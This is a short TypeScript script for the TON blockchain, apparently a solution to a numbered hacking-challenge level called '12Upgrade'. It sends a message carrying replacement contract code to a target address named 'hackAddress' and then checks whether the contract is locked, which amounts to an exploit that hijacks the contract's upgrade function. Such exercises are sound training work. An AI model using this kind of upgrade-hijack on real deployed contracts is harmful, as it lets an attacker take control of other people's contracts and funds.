import '@ton/test-utils';
import { Address, beginCell, Contract, ContractProvider, toNano, TupleBuilder } from '@ton/core';
import { compile, NetworkProvider } from '@ton/blueprint';
import { UpgradeContract, UpgradeContractConfig } from '../wrappers/12Upgrade';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQCGdN8HrLS9FZ29zZ0mKSrk-_mDIAOCgMGckNY6k4RI4gL3');
    const newUpgradeCode = await compile('12Upgrade');
    const newUpgradeContract = UpgradeContract.createFromConfig(
        new UpgradeContractConfig(),
        await compile('12Upgrade'),
    );
    const body = beginCell().storeUint(0xdbfaf817, 32).storeRef(newUpgradeCode).endCell();
    const result = await sender.send({ value: toNano('0.01'), to: hackAddress, body: body });
    const hackContract = provider.open(UpgradeContract.createFromAddress(hackAddress));

    console.log('result', result);
    console.log('is locked?', await hackContract.getLocked());
}
